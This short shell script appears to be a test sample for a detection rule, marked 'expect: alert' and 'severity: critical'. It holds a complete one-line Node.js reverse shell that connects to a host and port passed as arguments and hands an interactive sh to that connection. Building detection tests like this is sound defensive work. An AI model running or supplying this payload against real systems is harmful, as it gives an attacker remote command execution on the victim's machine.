#!/bin/sh
# @file node-stdio-socket.sh
# @brief Node starts sh and hands it the connection itself as its standard descriptors.
# @author Santiago Caicedo
#
# source: revshells.com, node.js, with the socket given to the child instead of piped
# mode: reverse-tcp
# needs: node
# expect: alert
# rule: R1
# severity: critical

exec node -e 'const net=require("net"),cp=require("child_process");const c=net.connect(Number(process.argv[2]),process.argv[1],()=>{cp.spawn("sh",["-i"],{stdio:[c,c,c]}).on("exit",()=>process.exit(0));});' "$1" "$2"
